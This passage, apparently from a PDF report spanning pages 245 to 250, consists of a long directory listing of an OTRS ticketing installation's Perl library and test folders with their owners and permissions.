  drwxrwsr-x. 6 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CGI
  drwxrwsr-x. 2 otrs apache 45 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CGI/HTML
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CGI/File
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CGI/Parse
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CGI/Emulate
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/CSS
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/LWP
  drwxrwsr-x. 2 otrs apache 51 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/LWP/Authen
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/LWP/Protocol
  drwxrwsr-x. 3 otrs apache 31 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2
  drwxrwsr-x. 3 otrs apache 16 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Basic
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Basic/PDF
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Basic/PDF/Filter

## Page 245

drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Content
   drwxrwsr-x. 6 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Resource
   drwxrwsr-x. 3 otrs apache 92 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Resource/Font
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/Font/CoreFont
   drwxrwsr-x. 3 otrs apache 74 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/ColorSpace
   drwxrwsr-x. 2 otrs apache 54 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/ColorSpace/Indexed
   drwxrwsr-x. 5 otrs apache 81 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Resource/CIDFont
   drwxrwsr-x. 2 otrs apache 89 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/CIDFont/CMap
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/CIDFont/CJKFont
   drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/CIDFont/TrueType
   drwxrwsr-x. 4 otrs apache 58 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/PDF/API2/Resource/XObject
   drwxrwsr-x. 3 otrs apache 53 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/XObject/Form
   drwxrwsr-x. 2 otrs apache 90 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/XObject/Form/BarCode
   drwxrwsr-x. 2 otrs apache 85 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/PDF/API2/Resource/XObject/Image
   drwxrwsr-x. 5 otrs apache 88 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Net
   drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Net/HTTP
   drwxrwsr-x. 3 otrs apache 35 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Net/IMAP
   drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Net/IMAP/Simple
   drwxrwsr-x. 2 otrs apache 34 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Net/SSLGlue
   drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Pod
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/URI
   drwxrwsr-x. 2 otrs apache 33 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/URI/urn
   drwxrwsr-x. 2 otrs apache 101 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/URI/file
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Set
   drwxrwsr-x. 3 otrs apache 21 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Sys
   drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Sys/Hostname
   drwxrwsr-x. 3 otrs apache 67 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/XML
   drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/XML/Parser
   drwxrwsr-x. 2 otrs apache 33 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Apache
   drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Date
   drwxrwsr-x. 2 otrs apache 60 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/HTML
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/HTTP
   drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/HTTP/Request
   drwxrwsr-x. 2 otrs apache 48 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/HTTP/Headers
   drwxrwsr-x. 3 otrs apache 29 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font
   drwxrwsr-x. 6 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font/TTF
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font/TTF/Kern
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font/TTF/Mort
   drwxrwsr-x. 2 otrs apache 45 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font/TTF/Woff
   drwxrwsr-x. 2 otrs apache 48 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Font/TTF/Features
   drwxrwsr-x. 4 otrs apache 64 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/JSON
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/JSON/PP

## Page 246

drwxrwsr-x. 2 otrs apache 63 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/JSON/backportPP
   drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/MIME
   drwxrwsr-x. 2 otrs apache 79 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/MIME/Field
   drwxrwsr-x. 2 otrs apache 54 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/MIME/Parser
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/MIME/Decoder
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Mail
   drwxrwsr-x. 2 otrs apache 55 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Mail/Field
   drwxrwsr-x. 2 otrs apache 102 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Mail/Mailer
   drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/REST
   drwxrwsr-x. 4 otrs apache 84 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/SOAP
   drwxrwsr-x. 3 otrs apache 58 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/SOAP/Lite
   drwxrwsr-x. 2 otrs apache 104 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/SOAP/Lite/Deserializer
   drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/SOAP/Transport
   drwxrwsr-x. 3 otrs apache 60 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Text
   drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Text/Diff
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/YAML
   drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/YAML/Dumper
   drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/YAML/Loader
   drwxrwsr-x. 2 otrs apache 37 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Algorithm
   drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Encode
   drwxrwsr-x. 2 otrs apache 36 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Apache2
   drwxrwsr-x. 3 otrs apache 41 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Class
   drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Class/Inspector
   drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Crypt
   drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Email
   drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Excel
   drwxrwsr-x. 3 otrs apache 31 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Excel/Writer
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Excel/Writer/XLSX
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Excel/Writer/XLSX/Package
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Excel/Writer/XLSX/Chart
   drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Linux
   drwxrwsr-x. 3 otrs apache 39 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Lingua
   drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Lingua/Translit
   drwxrwsr-x. 3 otrs apache 102 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Locale
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Locale/Codes
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Module
   drwxrwsr-x. 3 otrs apache 19 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Selenium
   drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Selenium/Remote
   drwxrwsr-x. 2 otrs apache 50 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Selenium/Remote/Mock
   drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Selenium/Remote/Driver
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/cpan-
lib/Selenium/Remote/Driver/Firefox
   drwxrwsr-x. 3 otrs apache 27 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Mozilla
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Mozilla/CA
   drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/JavaScript
   drwxrwsr-x. 3 otrs apache 17 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Schedule
   drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/Kernel/cpan-lib/Schedule/Cron
   drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/Language
   drwxrwsr-x. 2 otrs apache 8192 Apr 9 13:35 /opt/otrs/Kernel/Modules
   drwxrwsr-x. 7 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/GenericInterface
   drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Event

## Page 247

drwxrwsr-x. 5 otrs apache 60 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Operation
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Operation/Test
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Operation/Ticket
  drwxrwsr-x. 2 otrs apache 45 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Operation/Session
  drwxrwsr-x. 3 otrs apache 17 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Invoker
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Invoker/Test
  drwxrwsr-x. 2 otrs apache 74 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Mapping
  drwxrwsr-x. 3 otrs apache 17 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Transport
  drwxrwsr-x. 2 otrs apache 48 Feb 5 2016 /opt/otrs/Kernel/GenericInterface/Transport/HTTP
  drwxrwsr-x. 7 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts
  drwxrwsr-x. 39 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/DB
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/DB/XML
  drwxrwsr-x. 3 otrs apache 15 Feb 5 2016 /opt/otrs/scripts/test/ACL
  drwxrwsr-x. 2 otrs apache 36 Feb 5 2016 /opt/otrs/scripts/test/ACL/DB
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/scripts/test/PGP
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016 /opt/otrs/scripts/test/CPAN
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/scripts/test/Main
  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016 /opt/otrs/scripts/test/CustomerCompany
  drwxrwsr-x. 2 otrs apache 68 Feb 5 2016 /opt/otrs/scripts/test/Time
  drwxrwsr-x. 2 otrs apache 32 Feb 5 2016 /opt/otrs/scripts/test/YAML
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Daemon
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Daemon/DaemonModules
  drwxrwsr-x. 2 otrs apache 94 Feb 5 2016
/opt/otrs/scripts/test/Daemon/DaemonModules/SchedulerTaskWorker
  drwxrwsr-x. 2 otrs apache 42 Feb 5 2016 /opt/otrs/scripts/test/Config
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Package
  drwxrwsr-x. 2 otrs apache 42 Feb 5 2016 /opt/otrs/scripts/test/Cache
  drwxrwsr-x. 2 otrs apache 54 Feb 5 2016 /opt/otrs/scripts/test/Email
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016 /opt/otrs/scripts/test/Event
  drwxrwsr-x. 2 otrs apache 52 Feb 5 2016 /opt/otrs/scripts/test/Group
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/scripts/test/SMIME
  drwxrwsr-x. 3 otrs apache 18 Feb 5 2016 /opt/otrs/scripts/test/Queue
  drwxrwsr-x. 2 otrs apache 38 Feb 5 2016 /opt/otrs/scripts/test/Queue/Event
  drwxrwsr-x. 2 otrs apache 38 Feb 5 2016 /opt/otrs/scripts/test/Stats
  drwxrwsr-x. 2 otrs apache 43 Feb 5 2016 /opt/otrs/scripts/test/TemplateGenerator
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Layout
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Layout/Template
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Ticket
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Ticket/Event
  drwxrwsr-x. 3 otrs apache 22 Feb 5 2016 /opt/otrs/scripts/test/Ticket/Event/NotificationEvent
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016
/opt/otrs/scripts/test/Ticket/Event/NotificationEvent/Transport
  drwxrwsr-x. 2 otrs apache 93 Feb 5 2016 /opt/otrs/scripts/test/Ticket/TicketACL
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Ticket/TicketSearch
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/HTMLUtils
  drwxrwsr-x. 5 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/ProcessManagement
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/ProcessManagement/DB
  drwxrwsr-x. 2 otrs apache 62 Feb 5 2016 /opt/otrs/scripts/test/ProcessManagement/DB/Process
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/ProcessManagement/TransitionAction

## Page 248

drwxrwsr-x. 2 otrs apache 27 Feb 5 2016
/opt/otrs/scripts/test/ProcessManagement/TransitionValidation
  drwxrwsr-x. 3 otrs apache 47 Feb 5 2016 /opt/otrs/scripts/test/CloudService
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/scripts/test/CloudService/Backend
  drwxrwsr-x. 6 otrs apache 58 Feb 5 2016 /opt/otrs/scripts/test/Selenium
  drwxrwsr-x. 6 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Agent
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Agent/Admin
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Agent/Admin/ProcessManagement
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Agent/Admin/DynamicField
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Agent/AgentTicketActionCommon
  drwxrwsr-x. 2 otrs apache 62 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Agent/AgentStatistics
  drwxrwsr-x. 2 otrs apache 61 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Agent/AgentTicketPhone
  drwxrwsr-x. 2 otrs apache 25 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Basic
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Customer
  drwxrwsr-x. 10 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output
  drwxrwsr-x. 4 otrs apache 33 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/Preferences
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Output/Preferences/Agent
  drwxrwsr-x. 2 otrs apache 99 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Output/Preferences/Customer
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/NavBar
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/Ticket
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/FilterText
  drwxrwsr-x. 2 otrs apache 36 Feb 5 2016
/opt/otrs/scripts/test/Selenium/Output/CustomerNewTicket
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/CustomerUser
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/Dashboard
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Selenium/Output/ToolBar
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/PostMaster
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/scripts/test/Console
  drwxrwsr-x. 6 otrs apache 73 Feb 5 2016 /opt/otrs/scripts/test/Console/Command
  drwxrwsr-x. 4 otrs apache 32 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Dev
  drwxrwsr-x. 2 otrs apache 44 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Dev/Package
  drwxrwsr-x. 3 otrs apache 42 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Dev/Tools
  drwxrwsr-x. 3 otrs apache 42 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Dev/Tools/Database
  drwxrwsr-x. 2 otrs apache 48 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Dev/Tools/Database/XMLExecute
  drwxrwsr-x. 14 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Admin
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/CustomerCompany
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Admin/Role
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Admin/User
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/Package
  drwxrwsr-x. 2 otrs apache 73 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Admin/Group

## Page 249

drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/Queue
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/TicketType
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/Service
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/CustomerUser
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/WebService
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/SystemAddress
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Admin/StandardTemplate
  drwxrwsr-x. 15 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Maint
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Daemon
  drwxrwsr-x. 2 otrs apache 35 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Maint/Config
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Maint/Cache
  drwxrwsr-x. 2 otrs apache 26 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/SMIME
  drwxrwsr-x. 3 otrs apache 39 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Maint/Stats
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Stats/Dashboard
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Ticket
  drwxrwsr-x. 2 otrs apache 72 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/PostMaster
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Sessions
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/CloudServices
  drwxrwsr-x. 2 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/GenericAgent
  drwxrwsr-x. 3 otrs apache 18 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Database
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/Database/MySQL
  drwxrwsr-x. 2 otrs apache 34 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/SupportData
  drwxrwsr-x. 2 otrs apache 23 Feb 5 2016
/opt/otrs/scripts/test/Console/Command/Maint/SupportBundle
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/scripts/test/Console/Command/Internal
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/ObjectManager
  drwxrwsr-x. 2 otrs apache 20 Feb 5 2016 /opt/otrs/scripts/test/Frontend
  drwxrwsr-x. 2 otrs apache 62 Feb 5 2016 /opt/otrs/scripts/test/Language
  drwxrwsr-x. 26 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/ACL
  drwxrwsr-x. 2 otrs apache 89 Feb 5 2016 /opt/otrs/scripts/test/sample/PDF
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/PGP
  drwxrwsr-x. 2 otrs apache 30 Feb 5 2016 /opt/otrs/scripts/test/sample/XML

## Page 250

drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/Main
  drwxrwsr-x. 2 otrs apache 28 Feb 5 2016 /opt/otrs/scripts/test/sample/PackageManager
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/Crypt
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/SMIME
  drwxrwsr-x. 2 otrs apache 74 Feb 5 2016 /opt/otrs/scripts/test/sample/Stats
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/Loader
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/Ticket
  drwxrwsr-x. 2 otrs apache 31 Feb 5 2016 /opt/otrs/scripts/test/sample/HTMLUtils
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/ProcessManagement
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/PostMaster
  drwxrwsr-x. 2 otrs apache 64 Feb 5 2016 /opt/otrs/scripts/test/sample/Webservice
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/scripts/test/sample/AsynchronousExecutor
  drwxrwsr-x. 2 otrs apache 32 Feb 5 2016 /opt/otrs/scripts/test/sample/LinkObject
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/WebUploadCache
  drwxrwsr-x. 3 otrs apache 41 Feb 5 2016 /opt/otrs/scripts/test/sample/DynamicField
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/DynamicField/Driver
  drwxrwsr-x. 2 otrs apache 65 Feb 5 2016 /opt/otrs/scripts/test/sample/GenericAgent
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/EmailParser
  drwxrwsr-x. 2 otrs apache 69 Feb 5 2016 /opt/otrs/scripts/test/sample/AuthSession
  drwxrwsr-x. 2 otrs apache 84 Feb 5 2016 /opt/otrs/scripts/test/sample/VirtualFS
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/sample/StdAttachment
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/DynamicField
  drwxrwsr-x. 2 otrs apache 54 Feb 5 2016 /opt/otrs/scripts/test/CustomerUser
  drwxrwsr-x. 2 otrs apache 42 Feb 5 2016 /opt/otrs/scripts/test/GenericAgent
  drwxrwsr-x. 2 otrs apache 21 Feb 5 2016 /opt/otrs/scripts/test/UnitTest
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/EmailParser
  drwxrwsr-x. 11 otrs apache 4096 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface
  drwxrwsr-x. 2 otrs apache 65 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/ObjectLockState
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Event
  drwxrwsr-x. 2 otrs apache 24 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Requester
  drwxrwsr-x. 2 otrs apache 40 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Debugger
  drwxrwsr-x. 5 otrs apache 77 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Operation
  drwxrwsr-x. 2 otrs apache 19 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Operation/Test
  drwxrwsr-x. 2 otrs apache 87 Feb 5 2016
/opt/otrs/scripts/test/GenericInterface/Operation/Ticket
  drwxrwsr-x. 2 otrs apache 43 Feb 5 2016
/opt/otrs/scripts/test/GenericInterface/Operation/Session
  drwxrwsr-x. 3 otrs apache 33 Feb 5 2016 /opt/otrs/scripts/test/GenericInterface/Invoker
